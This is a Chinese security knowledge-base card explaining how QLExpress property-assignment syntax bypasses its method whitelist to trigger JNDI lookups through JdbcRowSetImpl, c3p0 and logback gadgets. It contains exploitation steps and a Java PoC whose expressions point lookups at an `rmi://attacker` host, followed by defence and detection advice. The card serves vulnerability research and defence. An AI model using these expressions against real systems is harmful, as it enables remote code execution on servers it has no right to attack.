---
id: web-java-expression-qlexpress-property-setter-getter-jndi-gadget
title: QLExpress 方法白名单下的属性 get/set 绕过：`obj.prop=...` 触发 setter、读属性触发 getter，打 JdbcRowSetImpl/c3p0/logback JNDI
type: scenario
domain: web
path: web/java/expression
technique: qlexpress-property-setter-getter-bypass-method-whitelist-jndi
tags:
- java
- qlexpress
- expression-injection
- jndi
- gadget
- setter
- getter
- whitelist-bypass
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1161
  verified_at: '2026-12-13T14:05:45+08:00'
  notes: 已对照原文与图01-21核对：executeInner 指令编译、executeInnerOriginalInstruction、OperateDataField.setObject、QLAliasUtils.setProperty→PropertyUtils.getPropertyType→PropertyUtilsBean.getPropertyDescriptor/setSimpleProperty/invokeMethod 调用栈（图01-08）与卡片一致；图11/18/21 显示 setForbidInvokeSecurityRiskMethods(true)+secureMethods(Integer.valueOf) 下 JdbcRowSetImpl、c3p0 JndiRefConnectionPoolDataSource、logback JNDIConnectionSource 三条属性赋值链均弹计算器；ActiveMQObjectMessage 需 Base64.decode（方法白名单下失效）与 TemplatesImpl 字段无 setter（图13/14）已如实写明；未复测。
url: /docs/web/java/expression/web-java-expression-qlexpress-property-setter-getter-jndi-gadget/
draft: false
kb_aliases:
- QLExpress 表达式注入
- QLExpress getter setter 利用
- 属性赋值触发 setter
- 读属性触发 getter
- 绕过方法白名单
- QLExpress JNDI
- JdbcRowSetImpl QLExpress
---

## 一句话结论

当 QLExpress 的 `ExpressRunner.execute` 对不可信表达式求值，且已用 `QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true)` + `setSecureMethods(...)` 限制显式方法调用时，表达式里的属性写法 `obj.prop = value` 仍会走 JavaBean 反射：QLExpress 用 `PropertyUtils.getPropertyType`/`PropertyDescriptor` 找到同名 setter 并 `invokeMethod` 调用；读 `obj.prop` 则触发 getter。于是只需 `new` 出带危险 setter/getter 的类并给属性赋值/读取，就能在不出现任何被白名单限制的方法名的情况下触发 JNDI：`JdbcRowSetImpl`（`dataSourceName`+`autoCommit`）、c3p0 `JndiRefConnectionPoolDataSource`（`jndiName`+`loginTimeout`）、logback `JNDIConnectionSource`（`jndiLocation`+读 `connection`）均可直接打。

## 原理

- **编译与执行模型**：`ExpressRunner.execute` 把表达式编译成 `InstructionSet`，`executeInnerOriginalInstruction` 逐条执行。`u.name="gaoren"` 会被拆成 `LoadData`/`LoadAttr`/`OP: FieldCall:name`/`OP: =` 等指令——赋值最终落到 `OperateDataField.setObject`。
- **赋值→setter 的反射路径**：QLExpress 的 `QLAliasUtils.setProperty`/`ExpressUtil.setProperty` 调用 `PropertyUtils.getPropertyType(bean, name)`，后者经 `PropertyUtilsBean.getPropertyDescriptor` 从类中取出所有 setter 的 `PropertyDescriptor`；有 setter 时返回类型并最终进入 `PropertyUtilsBean.setSimpleProperty` → `invokeMethod(writeMethod, bean, values)` 反射调用 setter。**没有 setter 的属性 `getPropertyType` 返回 null，赋值被静默跳过**——这与 fastjson 直接写字段不同，是 QLExpress 利用面的主要限制。
- **读属性→getter**：表达式读取 `obj.prop` 时走属性 get 指令，调用对应的 `getXxx()`（例：`TemplatesImpl.outputProperties` 触发 `getOutputProperties()`）。
- **白名单为什么被绕过**：`setForbidInvokeSecurityRiskMethods(true)` 与 `setSecureMethods` 拦截的是表达式里**显式写出的方法调用**（如 `Runtime.getRuntime()`、`xxx.lookup(...)`）。属性语法本身不是“方法调用”，但 QLExpress 在内部用 `PropertyUtils` 反射调用 setter/getter，不经过 secureMethods 检查，因而只受“类能否被 new/import”限制。
- **为什么 JNDI 链最合适**：赋值型利用只要求目标类的危险属性有 setter，且通常只需 2 个属性；JDK 自带 `JdbcRowSetImpl` 的 `setDataSourceName`+`setAutoCommit` 即可完成 `InitialContext.lookup`，c3p0/logback 的同类类各有 `setJndiName`/`setJndiLocation` 等 setter，命中率最高。
- **典型链细节**：
  - `JdbcRowSetImpl`：`setAutoCommit(true)` 在 `conn==null` 时调用 `connect()`，后者对 `getDataSourceName()` 执行 `new InitialContext().lookup(...)`；`setDataSourceName` 先赋值保证参数可控。
  - c3p0 `JndiRefConnectionPoolDataSource`/`JndiRefForwardingDataSource`：`setLoginTimeout(int)` 内部调用 `inner()` → `dereference()` → `InitialContext.lookup(getJndiName())`；赋值 `jndiName` + `loginTimeout=0` 即触发。
  - logback `JNDIConnectionSource`：赋值 `jndiLocation` 后读取 `connection` 属性触发 `getConnection()` → `lookupDataSource()` → `InitialContext.lookup(jndiLocation)`。
- **不可用的链**：`ActiveMQObjectMessage` 的 `getObject` 虽有二次反序列化，但 `content` 需要 `ByteSequence.data` 为 `byte[]`；纯属性语法只能塞字符串，必须用 `Base64.getDecoder().decode(...)` 这类方法调用，方法白名单下失效（原文在另一环境靠该方法弹计算器）。`TemplatesImpl` 读 `outputProperties` 能到 `getOutputProperties`，但 `_bytecodes`/`_name`/`_tfactory` 等字段无 setter，属性语法无法填充，链不完整。

## 触发条件

- 应用把不可信输入交给 QLExpress 求值（规则引擎、脚本配置、表达式字段等），且表达式允许 `import`/`new` 与属性访问语法。
- 安全策略仅限制方法调用（`setForbidInvokeSecurityRiskMethods(true)`/`setSecureMethods`），未限制类实例化与属性读写。
- classpath 含可用 gadget：JDK 自带 `com.sun.rowset.JdbcRowSetImpl`，或有 c3p0、logback 等依赖。
- 目标能访问攻击者 LDAP/RMI 服务，或存在本地 JNDI 工厂绕过 JDK 高版本限制。

## 利用步骤

1. 确认 QLExpress 执行入口与运行策略（是否 `setForbidInvokeSecurityRiskMethods(true)`、`setSecureMethods` 内容、是否禁 `import`/`new`）。
2. 选链：JDK 自带优先 `JdbcRowSetImpl`；有 c3p0 用 `JndiRefConnectionPoolDataSource`；有 logback 用 `JNDIConnectionSource`。
3. 构造纯属性表达式（不出现 lookup/exec 等被拦方法名），先用无害属性验证赋值/getter 是否生效（如给 POJO 赋值并回读）。
4. 启动 LDAP/RMI 恶意服务（JDK 8u191+ 准备本地 ObjectFactory/BeanFactory 载荷），执行表达式，观察目标对 JNDI 端口的外连。
5. 成功后按 JDK 版本换本地工厂收尾；必要时换第二条链（c3p0/logback）规避依赖缺失。
6. 若表达式连属性访问也被策略限制，改用其它表达式引擎入口或寻找允许 `new` 的语法点。

## PoC

```java
// 运行环境：QLExpress 已开启方法白名单（只允许 Integer.valueOf），属性赋值仍可用
ExpressRunner runner = new ExpressRunner();
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
Set<String> secureMethods = new HashSet<>();
secureMethods.add("java.lang.Integer.valueOf");
QLExpressRunStrategy.setSecureMethods(secureMethods);

// 1) JdbcRowSetImpl：setDataSourceName + setAutoCommit -> connect -> InitialContext.lookup
String e1 = "import com.sun.rowset.JdbcRowSetImpl;\n" +
        "JdbcRowSetImpl jbc = new JdbcRowSetImpl();\n" +
        "jbc.dataSourceName=\"rmi://attacker:1099/hello\";\n" +
        "jbc.autoCommit=true;";
runner.execute(e1, new DefaultContext<String,Object>(), null, true, false);

// 2) c3p0：setJndiName + setLoginTimeout -> inner/dereference -> lookup
String e2 = "import com.mchange.v2.c3p0.JndiRefConnectionPoolDataSource;\n" +
        "JndiRefConnectionPoolDataSource j = new JndiRefConnectionPoolDataSource();\n" +
        "j.jndiName=\"rmi://attacker:1099/hello\";\n" +
        "j.loginTimeout=0;";
runner.execute(e2, new DefaultContext<String,Object>(), null, true, false);

// 3) logback：setJndiLocation + 读 connection 属性 -> getConnection -> lookupDataSource -> lookup
String e3 = "import ch.qos.logback.core.db.JNDIConnectionSource;\n" +
        "JNDIConnectionSource j = new JNDIConnectionSource();\n" +
        "j.jndiLocation=\"rmi://attacker:1099/hello\";\n" +
        "j.connection;";
runner.execute(e3, new DefaultContext<String,Object>(), null, true, false);
```

（原文在本地 JNDI 服务下用三条表达式分别弹出计算器；依赖缺失时换链。）

## 变体与关联

- 同一批 setter/getter gadget 在 fastjson/Jackson 等入口下的版本见 .NET/Java 反序列化各卡与此类 JNDI 清单卡；本卡的可复用点是“QLExpress 属性语法 → PropertyUtils 反射 setter/getter”这一触发层。
- 若方法调用未被限制：可直接 `Base64.getDecoder().decode(...)` 构造 `ActiveMQObjectMessage` 的 byte[] content 打二次反序列化，或用显式方法调用链（如 TemplatesImpl 配合可写字段）。
- 其它依赖少见但可试的 setter/getter JNDI 类：`RegistryManagedRuntime`、`JNDIManagedRuntime`、`DefaultTransactionManagerLookup` 等（原文总结提及，未逐一展开）。
- 边界：QLExpress 若启用更严格沙箱（同时禁 `new`/`import`/属性访问）、`JdbcRowSetImpl` 被黑名单点名、JDK 完全阻断 JNDI 远程加载且无本地工厂时链断。

## 检测与防御

- 代码层：不要把不可信输入交给表达式引擎；必须使用时启用 QLExpress 的安全沙箱/类名与包名黑名单，同时限制**类实例化（new/import）与属性读写**，不能只限制方法调用（`setForbidInvokeSecurityRiskMethods` 不覆盖 PropertyUtils 的 setter/getter 反射）。禁止加载 `com.sun.rowset.*`、c3p0、logback JDBC 等非业务类。
- 运行层：JNDI 出站限制（JDK 默认远程 codebase 限制保持开启）、限制应用服务器出站 LDAP/RMI；对 `InitialContext.lookup`、`NamingManager.getObjectInstance` 调用栈与异常外连做监控。
- 检测：表达式/规则内容中出现 `import`+`new`、`dataSourceName`/`jndiName`/`jndiLocation`、`ldap://`/`rmi://` 等高危属性名与协议串；QLExpress 执行日志中 `PropertyUtilsBean.setSimpleProperty`/`invokeMethod` 的异常类名；短时间内表达式引擎进程的外连行为。
